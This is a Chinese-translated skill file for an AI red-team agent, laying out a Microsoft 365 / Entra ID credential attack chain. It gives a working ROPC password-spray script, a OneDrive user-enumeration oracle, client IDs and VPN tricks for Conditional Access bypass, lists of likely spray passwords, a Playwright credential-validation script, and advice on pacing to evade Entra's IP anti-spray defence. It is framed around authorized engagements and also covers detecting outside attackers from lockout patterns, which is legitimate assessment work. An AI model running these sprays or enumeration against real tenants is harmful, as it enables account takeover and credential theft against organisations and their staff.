---
name: m365-entra-attack
description: Microsoft 365 / Entra ID red-team attack chain — current 2026 reality. AADSTS code reference, user enumeration vectors (with hardening status), Smart Lockout math, Conditional Access bypass options, ROPC + SAML SSO browser flow, Burp/Playwright templates. Built from authorized red-team work where ROPC spray surfaced pre-existing lockouts and CA-blocked credentials, plus real-time external attacker activity correlation. Use for any M365/Entra credential attack, password spray, user enumeration, CA-bypass exploration, or active-attacker-detection scenario.
sources: authorized-engagement, microsoft-docs, AADInternals
report_count: 1
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/m365-entra-attack/SKILL.md](../../../../skills/m365-entra-attack/SKILL.md)

## 何时使用本技能

触发条件：

- 目标使用 M365 / Entra ID（autodiscover.* 记录、login.microsoftonline.com 重定向、技术栈笔记中的 "Microsoft Office 365"）
- 你拥有企业邮箱列表或被窃取器泄露的凭据
- 评估项目涉及 "credential spray"、"password spray"、"Entra attack"、"ATO via M365"
- 在侦察中看到 `*.onmicrosoft.com`、`*-my.sharepoint.com`、`enterpriseregistration.*`、`enterpriseenrollment.*`
- 客户提及 "Conditional Access"、"MFA bypass"、"compliant device"

不要用于：

- 仅本地部署的 Active Directory（使用单独的 AD 攻击技能）
- 服务到服务的 token 攻击（不同威胁模型）
- 需要钓鱼的攻击链（由钓鱼技能覆盖）—— 但你可以在此准备凭据验证步骤

---

## 租户发现（msftrecon）

```bash
# For each owned domain
msftrecon -d client.example
msftrecon -d clientltd.example
msftrecon -d sister-brand-school.example
```

输出中的关键字段：

- **租户 ID**（不同域可能共享同一个租户，也可能各自独立 —— 务必测试所有自有域）
- **Federation Information.Namespace Type** = `Managed`（仅云端，ROPC 可用）| `Federated`（ADFS，不同攻击）
- **SharePoint Detected**（Yes = 有 OneDrive 枚举向量可用）
- **Communication Services Teams/Skype**（认证后的横向目标）
- **Admin Consent Endpoint accessible**（同意钓鱼攻击面）

**危险信号：** 如果组织为姐妹域拥有多个 Entra 租户，每个都是独立的攻击面，各有自己的用户列表、锁定策略和 CA 配置。不要假设一次喷洒就能覆盖全部。

---

## AADSTS 代码参考（熟记）

| AADSTS | 含义                        | 锁定影响     | 该怎么做                                 |
| ------ | --------------------------- | ------------ | ---------------------------------------- |
| 50034  | 用户不存在                  | 无           | 跳过；从喷洒列表移除                     |
| 50126  | 用户名/密码无效             | +1 尝试计数  | 用户存在 —— 稍后尝试其他密码（在上限内） |
| 50053  | 账户已锁定（Smart Lockout） | 无（已锁定） | 既有状态 → 标记给 SOC；不要重试          |
| 53003  | CA 阻止 token 签发          | +1 尝试计数  | **密码有效** —— 停止，密码正确           |
| 50076  | 需要 MFA                    | +1 尝试计数  | **密码有效** —— 需要第二因素             |
| 50079  | 需要强认证                  | +1 尝试计数  | **密码有效** —— 同 50076                 |
| 50158  | 需要外部认证                | +1 尝试计数  | **密码有效** —— 联合 MFA                 |
| 530003 | 需要设备状态                | +1 尝试计数  | **密码有效** —— 需要合规设备             |
| 65001  | 需要同意                    | +1 尝试计数  | 应用同意问题，非认证问题                 |
| 700016 | 应用不在租户中              | 无           | 用户在不同租户 —— 调整目标               |
| 90002  | 租户不存在                  | 无           | 租户拼写错误 / 死租户                    |

**关键洞察：** {53003, 50076, 50079, 50158, 530003} 中的任何代码都意味着**密码正确** —— Microsoft 只在凭据验证成功后才返回这些。即使无法获得 token，也要记录为已确认有效的发现项。

---

## Smart Lockout 计算（上限纪律）

**Microsoft 默认策略：**

- 10 分钟内 10 次失败登录 → 锁定 1 分钟
- 20 次失败登录 → 渐进更长的锁定（指数退避）
- 计数器在**所有认证流程**之间共享（ROPC + SAML + IMAP + EWS + SMTP + device-code）

**评估纪律：**

- 硬上限：每个用户**每个评估项目生命周期内** ≤2 次密码尝试（某些评估项目：1 次）
- 状态文件使用原子写入 —— 绝不要让两次测试运行竞争计数器
- 终止开关：若观察到超过 N 个 LOCKED 响应则停止运行（暗示既有攻击者活动，或你数错了；无论如何先暂停）

**数学保证：** 每用户 1 次尝试时，**你不可能造成 Smart Lockout**（1 < 10）。因此你看到的任何 AADSTS50053 都是既有的 → 用它做主动攻击者检测（见 `mid-engagement-ir-detection` 技能）。

---

## 用户枚举 —— 向量 + 加固状态（2026 年 5 月）

### ❌ 已加固（不再具有差异性）

```http
GET /getuserrealm.srf?login=<email>&xml=1
```

对任何匹配租户自有域的邮箱返回完全相同的 XML。**仅租户级，非用户级。**

```http
POST /common/GetCredentialType
{"username":"<email>", "isOtherIdpSupported":true, ...}
```

无正确会话时返回 `AADSTS1659001`（缺少 flowToken）—— 无法枚举。

```http
GET /autodiscover/autodiscover.json/v1.0/<email>?Protocol=AutodiscoverV1
```

对任何地址返回相同的 200 + 相同 JSON 体。约 2024 年加固。

### ✅ 仍然有效（2026 年 5 月 —— 跟踪保质期）

**OneDrive 个人站点差异：**

```http
GET /personal/<user>_<domain>_com/_layouts/15/onedrive.aspx HTTP/1.1
Host: <tenant>-my.sharepoint.com
```

- **302 → 用户存在**（需认证的重定向到 Authenticate.aspx）
- **404 → 用户不存在**（404 FILE NOT FOUND）
- 零认证尝试 → 零锁定影响
- 额外收益：`Sprequestduration` 头对存在用户更快（约 40ms）对比不存在用户约 600ms —— 次级时序 oracle

**注意事项：**

- 仅当租户已配置 SharePoint 时有效（检查 msftrecon 的 `SharePoint Detected: Yes`）
- Microsoft 正在随时间加固这些端点 —— 依赖前重新验证
- 某些用户可能存在于 Entra 但未配置 OneDrive（取决于许可证）—— 可能出现假阴性

**2026-05-17 重新验证（授权评估再验证）：** 截至 2026-05-17，OneDrive 枚举原语**仍然有效**。校准：有许可证的用户返回 HTTP 200，响应体约 57KB；不存在的用户 / 共享邮箱账户返回 404，0 字节。/personal/ 根路径（不含 /_layouts/15/onedrive.aspx）返回相同的差异结果。

**杀手级用例：许可证差异 = 账户类别信号。** 将 OneDrive 200/404 与 ROPC AADSTS50034/50126 交叉对照：

| OneDrive | ROPC                          | 分类                                                                                                   |
| -------- | ----------------------------- | ------------------------------------------------------------------------------------------------------ |
| 200      | AADSTS50076（需 MFA）或 50126 | **有许可证的普通用户**（真实员工，强制 MFA）                                                           |
| 200      | AADSTS50034                   | （不应发生 —— 不一致，需调查）                                                                         |
| 404      | AADSTS50126                   | **共享邮箱 / 功能 / 服务账户**（无 OneDrive 许可证，有密码）—— 历史上免 MFA 的类别，密码猜测的首选目标 |
| 404      | AADSTS50034                   | 租户中不存在                                                                                           |
| 404      | AADSTS50076                   | 边缘情况（功能账户但强制 MFA —— 罕见）                                                                 |

OneDrive-404 + ROPC-50126 组合是**“可能绕过 MFA 的功能账户”的信号** —— 管理员常因自动化无法满足 MFA 而将其从 CA 策略中豁免。在授权评估再验证中发现了其用处：识别出 `noreply@`、`purchase@`、`accounts@`、`postmaster@`、`transport@` 作为功能账户候选（对任何集团型租户都很典型）。

**ROPC AADSTS50034 / AADSTS50126 差异：**

- AADSTS50034（用户不存在）不会增加 Smart Lockout 计数器
- AADSTS50126（密码错误）会增加
- 因此每用户 1 次尝试的喷洒可用作粗粒度用户存在性枚举器（每个 AADSTS50034 = 未命中，每个 AADSTS50126 = 命中 + 消耗 1 次尝试）

---

## Conditional Access 绕过选项（大多被阻止，但仍需记录）

| 向量                                                                        | 状态（2026）     | 备注                                                                                                                                                                            |
| --------------------------------------------------------------------------- | ---------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 不同 ROPC client_id（Microsoft Graph PowerShell vs Azure CLI vs Office）    | 有时有效         | CA 可按应用设置；尝试 `1b730954-1685-4b74-9bfd-dac224a7b894`（Graph PS）、`04b07795-8ddb-461a-bbee-02f9e1bf7b46`（Azure CLI）、`d3590ed6-52b3-4102-aeff-aad2292ab01c`（Office） |
| 不同资源（graph.microsoft.com / outlook.office.com / management.azure.com） | 有时有效         | CA 范围可按资源设置                                                                                                                                                             |
| EWS / IMAP / POP3 / SMTP Basic Auth                                         | 大多已禁用       | MS 于 2022 年 10 月弃用 Basic Auth；存在按账户例外                                                                                                                              |
| FOCI（Family of Client IDs）                                                | Token 刷新路径   | 使用来自一个 FOCI 客户端的刷新 token 为另一个客户端铸造 token                                                                                                                   |
| Device-code 钓鱼                                                            | 有效             | 需要用户侧交互（许多评估项目的 OOS）                                                                                                                                            |
| 合规设备模拟                                                                | 困难             | 需要 Intune 设备注册 —— 高成本，无内部人员通常不可能                                                                                                                            |
| AiTM 会话 cookie 窃取                                                       | 有效（配合钓鱼） | 现代主要技术 —— 非钓鱼评估项目范围外                                                                                                                                            |
| FOCI + Family Refresh Token 窃取                                            | 认证后           | 需要已持有 token                                                                                                                                                                |
| 通过不同 SP 的 SAML SSO                                                     | 有时             | 每个企业应用有自己的 CA 策略；CA 更弱的应用 = 支点                                                                                                                              |
| 通过 VPN 的地理绕过                                                         | 有时             | 若“受信位置”CA 策略包含公司总部 IP，则使用位于那里的 VPN 出口                                                                                                                   |

**本次评估的关键洞察：** 在具有通用 CA 策略（合规设备 + MFA）的租户中，上述所有路径都以相同流程返回 AADSTS53003。凭据有效，但无法从外部使用。**完成钓鱼的 cookie 窃取是唯一现实的对手路径。** 向客户清楚记录这一点，使其理解威胁模型。

---

## ROPC 密码验证（经典测试）

**单次尝试验证器模式（Python）：**

```python
import urllib.request, urllib.parse, ssl, time, json, os
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
ATTEMPT_FILE = "engagement_log/o365_attempts.json"
HARD_CAP = 1  # or 2 — never higher

def attempt(email, password):
    state = json.load(open(ATTEMPT_FILE)) if os.path.exists(ATTEMPT_FILE) else {}
    if state.get(email.lower(), 0) >= HARD_CAP:
        return {"status": "SKIPPED_CAP"}
    body = urllib.parse.urlencode({
        "resource": "https://graph.windows.net",
        "client_id": "1b730954-1685-4b74-9bfd-dac224a7b894",  # Microsoft Graph PowerShell
        "client_info": "1",
        "grant_type": "password",
        "username": email,
        "password": password,
        "scope": "openid",
    }).encode()
    state[email.lower()] = state.get(email.lower(), 0) + 1
    json.dump(state, open(ATTEMPT_FILE+".tmp", "w"))
    os.replace(ATTEMPT_FILE+".tmp", ATTEMPT_FILE)  # atomic
    req = urllib.request.Request(
        "https://login.microsoftonline.com/common/oauth2/token",
        data=body, method="POST",
    )
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        r = urllib.request.urlopen(req, context=ctx, timeout=15)
        body = json.loads(r.read())
        # PARSE AS JSON — see CRITICAL TRAP below about substring matching
        if "access_token" in body:    # ← JSON key check, NOT substring
            return {"status": "VALID", "body": body}
        return {"status": "STATUS_200_NO_TOKEN", "body": body}
    except urllib.error.HTTPError as e:
        msg = e.read().decode(errors="ignore")
        for code, status in [
            ("AADSTS50034", "INVALID_USER"),
            ("AADSTS50126", "INVALID_PW"),
            ("AADSTS50053", "LOCKED"),
            ("AADSTS53003", "VALID_CA_BLOCK"),
            ("AADSTS50076", "VALID_MFA"),
            ("AADSTS50079", "VALID_MFA"),
        ]:
            if code in msg:
                return {"status": status, "code": code}
        return {"status": "OTHER", "msg": msg[:200]}
```

### ⚠ 关键陷阱 —— AADSTS50076 响应体包含字面 `"access_token"` 子串

当 CA 策略要求 MFA 且 ROPC 无法满足时，Entra 返回的错误体**包含**一个 `claims` 字段，列出 CA 策略 ID 作为步进认证挑战：

```json
{
  "error": "invalid_grant",
  "error_description": "AADSTS50076: ...you must use multi-factor authentication...",
  "error_codes": [50076],
  "suberror": "basic_action",
  "claims": "{\"access_token\":{\"capolids\":{\"essential\":true,\"values\":[\"<policy-id-1>\",\"<policy-id-2>\"]}}}"
}
```

**`"access_token"` 子串出现在 CA claims 挑战 JSON 内。** 宽松的子串检查 `if "access_token" in raw_body:` 会把每次被 MFA 阻止的尝试都误报为成功签发 token。

**始终解析 JSON，然后检查 `if "access_token" in parsed_dict:`** —— 绝不要对 OAuth 错误体做子串匹配。这是 2026-05-17 授权评估再验证中发现的：一次子串检查在 Sway/Yammer/Bookings/Tunnel client_id 上产生了 7 个误报的“CA 绕过”，而它们实际上都在正确执行 MFA。

`claims.access_token.capolids` 的值是租户内部的 Conditional Access 策略 ID —— 有用的侦察补充信息，但不是 token。在评估笔记中将其记录为“触发的 CA 策略 ID”—— 它们是防御方一侧的面包屑，不是攻击方一侧的胜利。

**节奏：**

- **绝不使用并发。单线程、串行、控速。这是硬性规则，不是可调参数。** Entra 有一层独立于按用户 Smart Lockout 的 IP 声誉反喷洒层。触发它的是并发 —— 而非每用户尝试数。一旦触发，它会对你只命中一次的账户批量返回 `AADSTS50053`（LOCKED）（数学上不可能是真实的按用户锁定 → 它们是 IP 级拒绝），这 (a) **污染你的存在性数据** —— 50053 现在含义模糊，且你已耗尽 1/user 上限而无法重新测试 —— 以及 (b) 在租户中**将你的出口 IP 标记为喷洒源**。在授权评估中现场观察到：从串行切换到 12 线程在 15s 内产生了约 183 个假 `AADSTS50053`，而 454 次控速尝试中仅有 1 个。
- 早先“≤30 req/sec 没问题”的指导对真实租户具有**误导性** —— 将其理解为“带 1.5–3s 抖动的串行”，绝不要理解为“并行到 30/s”。
- 按用户：来自状态文件的硬上限在锁定因果性上才是唯一重要的；串行控速在 IP 声誉上才重要。
- 随机抖动（尝试间 1.5–5s）以获得更少机器特征的签名。
- **终止开关：** 若在一次上限为 1/user 的运行中出现 >~5 个 `AADSTS50053`，停止 —— 你要么触发了 IP 反喷洒（你的问题，放慢 / 轮换 IP / 等待冷却），要么检测到真实的外部喷洒（一项发现）。无论哪种，先暂停并诊断再继续。

---

## SAML SSO 浏览器流程（当 CA 阻止 ROPC 时用于确定性凭据验证）

当 ROPC 返回 AADSTS53003 时，你已经证明了密码。为了在两条认证路径上都证明它（并捕获 Microsoft 的 CA 阻断页面作为证据），通过 Playwright 走一遍 SAML SSO：

```python
import asyncio
from playwright.async_api import async_playwright

async def saml_validate(target_sp_url, username, password, screenshot_dir):
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True, args=["--ignore-certificate-errors"])
        context = await browser.new_context(ignore_https_errors=True)
        page = await context.new_page()
        # Step 1: navigate to SP
        await page.goto(target_sp_url, wait_until="networkidle", timeout=30000)
        # Step 2: click sign-in (selectors vary per SP)
        for sel in ["button:has-text('Sign in')", "a:has-text('Login')", "button:has-text('Azure')"]:
            try:
                await page.locator(sel).first.click(timeout=3000)
                break
            except: continue
        await page.wait_for_load_state("networkidle", timeout=20000)
        # Step 3: submit username at Microsoft
        await page.locator('input[name="loginfmt"], input[type="email"]').first.fill(username)
        await page.locator('input[type="submit"], #idSIButton9').first.click()
        await page.wait_for_load_state("networkidle", timeout=20000)
        # Step 4: submit password
        await page.locator('input[name="passwd"], input[type="password"]').first.fill(password)
        await page.locator('input[type="submit"], #idSIButton9').first.click()
        await page.wait_for_load_state("networkidle", timeout=30000)
        # Step 5: capture
        await page.screenshot(path=f"{screenshot_dir}/saml_final.png", full_page=True)
        content = await page.content()
        cookies = await context.cookies()
        await browser.close()
        # Check outcome
        low = content.lower()
        if "convergedconditionalaccess" in low or "53003" in low:
            return "CA_BLOCKED"  # cred valid, CA wall
        elif "verify your identity" in low or "approve sign in" in low:
            return "MFA_REQUIRED"  # cred valid, MFA wall
        elif "we couldn't sign you in" in low or "wrong" in low:
            return "INVALID"
        elif "<post-auth-landing-marker>" in low or "dashboard" in low:
            return "FULL_SUCCESS"  # session obtained (replace marker per target app)
        return "UNCLEAR"
```

Microsoft 的 `ConvergedConditionalAccess` 页面（源码中的 PageID）是 CA 阻断的确定性证据。

---

## 通过锁定差异检测主动攻击者

若尽管有每用户 1 次尝试的上限，你仍在多个用户上看到 `AADSTS50053`（LOCKED）：

1. **这些锁定不是你造成的**（数学：1 < 10）。
2. **外部攻击者正在积极喷洒该租户。**
3. **按字母顺序对锁定用户聚类 —— 如果它们聚集，攻击者在使用排序的用户名列表。**
4. **对比喷洒开始与喷洒结束之间的锁定计数** —— 你的会话期间出现的新锁定 = 攻击者*此刻*正在活动。
5. **将锁定的邮箱列表记录为发现项**（SOC 可操作 —— 他们为这些用户拉取登录日志）。

这是任何 M365 喷洒评估中**影响最大的副产品**。务必跟踪并报告。

---

## 常见喷洒密码模式（多品牌企业目标）

- `<BrandName>@<Year>` —— `<Brand>@2026`、`Tata@2026`
- `<BrandName>@123` —— `<Brand>@123`（非常常见）
- `<PlantCity>@<Year>` —— `<City1>@2026`、`<City2>@2026`（生产工厂城市）
- `<EmployeeID-as-password>` —— 在遗留应用中常见（PAN 号、员工代码、电话后 4 位）
- `Password@<year>`、`Welcome@<year>`、`Admin@<year>` —— 通用默认值
- `<BrandName>@<Y2-digits>` —— `<Brand>@26`

**评估注意事项：** 当客户提供泄露凭据转储（窃取器日志）时，优先使用它们。每条泄露凭据都是针对该用户最强已知猜测的 1 次上限尝试。

---

## 评估日志记录（强制）

每次 M365 尝试都记录到 JSONL：

```json
{"ts":"2026-05-08T14:40:53","email":"user1@<client>.example","pw_first4":"<r4>","status":"VALID_CA_BLOCK","code":"AADSTS53003","attempts_used":1}
```

**按用户跟踪器**（原子）：

```json
{"user1@<client>.example": 1, "user2@<client>.example": 1, ...}
```

**IP 轮换日志**（按天）：

```
2026-05-08	<src-ip>	<ISP-AS>	<operator-handle>	Round 2 spray
```

这三个工件都是报告的可交付证据。它们作为状态保留到下一个评估项目。

---

## 真实世界发现模板（来自授权评估）

用于报告：

**发现项：261 个 Entra 账户处于既有锁定状态**

- 主题：检测到活跃的外部密码喷洒活动
- 证据：`o365_results.jsonl` 过滤 `status=LOCKED`
- 数学：每用户 1 次尝试 × 261 个 LOCKED ≠ 我们造成的
- SOC 行动：拉取这 261 个账户过去 30-60 天的登录日志

**发现项：有效的 M365 凭据 —— `<user>:<password>`（CA 阻断）**

- 主题：已确认的有效凭据
- 证据：ROPC AADSTS53003 + SAML SSO `ConvergedConditionalAccess` 页面截图
- Microsoft 文档摘录：“AADSTS53003 仅在密码验证之后返回”
- 建议：强制密码重置，在整个组织内审计类似模式

---

## 反模式（不要做这些）

- **不要对同一用户使用泄露凭据跨多个资源尝试** —— 当 CA 阻止所有路径时只是浪费上限，没有边际收益
- **不要在 AADSTS50053 之后重试** —— 账户已锁定，你只会再次看到锁定
- **完全不要并行 ROPC/认证请求** —— 仅串行 + 控速。并发会触发 Entra 的 IP 声誉反喷洒（独立于 Smart Lockout），充斥假 `AADSTS50053`，污染结果，并标记你的 IP。“通过加线程加快速度”的代价大于收益。唯一安全的加速是先移除死用户/不存在的用户（小的 `GetCredentialType` 批次 <60），而不是提高并发。
- **不要忘记测试所有 Entra 租户** —— 姐妹域常常有独立租户且密码策略不同
- **不要撤回 CA 阻断发现项** —— AADSTS53003 意味着密码正确；这正是重点

---

## 工具

```bash
pip install --break-system-packages msftrecon o365spray  # may need to clone msftrecon from GitHub
brew install pandoc                                       # for report generation
go install -v github.com/projectdiscovery/...             # PD toolkit for general recon
```

预构建的 `m365_validator.py` 模板位于评估工作目录 `engagement_log/m365_validator.py`。根据你的评估调整 `attempt()` 函数。

---

## 相关技能与利用链

- **`hunt-mfa-bypass`** —— AADSTS50053（锁定）vs AADSTS50126（密码错误）vs AADSTS50076（需要 MFA）是免费的因素存在性 oracle。利用链原语：观察到 M365 AADSTS50053 锁定差异 → 用户有 MFA 但遗留认证上没有 CA 强制 → `hunt-mfa-bypass` 因素探测（SMS 回退、语音回退、OAuth device-code 流程、针对遗留端点的 ROPC）→ 通过遗留协议路径绕过 Conditional Access。
- **`hunt-ntlm-info`** —— 本地 NTLM 拓扑泄露为 Entra 喷洒提供输入。利用链原语：SharePoint/Exchange/IIS 匿名 NTLM Type-2 → AV_PAIR 解码得到 `corp.example.com` → `m365-entra-attack` 通过 openid-configuration 解析 Entra 租户 → 以现实的 UPN 格式进行 ROPC 喷洒。
- **`okta-attack`** —— 混合组织运行 Okta 作为 IdP 并联合到 Entra。利用链原语：M365 `getuserrealm` 返回 `NameSpaceType: Federated` 且 AuthURL 指向 `*.okta.com` → 转向 `okta-attack` 进行租户枚举 → Okta ATO → 对 Entra 的 SAML 断言 → 完整 M365 访问。
- **`hunt-saml`** —— 联合租户接受已签名的 SAML 断言；对联合 IdP 的 XSW 或签名剥离可完全绕过 Entra 的控制。利用链原语：`getuserrealm` 揭示联合 → IdP 指纹识别（ADFS / Okta / PingFederate）→ `hunt-saml` 对 IdP 的 `/adfs/ls/` 或等价路径执行 XSW1-XSW8 → 伪造断言 → Entra 授予访问。
- **`redteam-report-template`** —— M365 发现项需要清晰的租户/用户/CA 策略框架，因为爆炸半径是“组织使用的每一项 Microsoft 服务”。利用链原语：本技能验证的发现项 → 通过 `triage-validation` 的 7-Question Gate → 通过 `redteam-report-template` 打包，明确爆炸半径（哪些应用、哪些用户、哪些数据）用于客户交付。
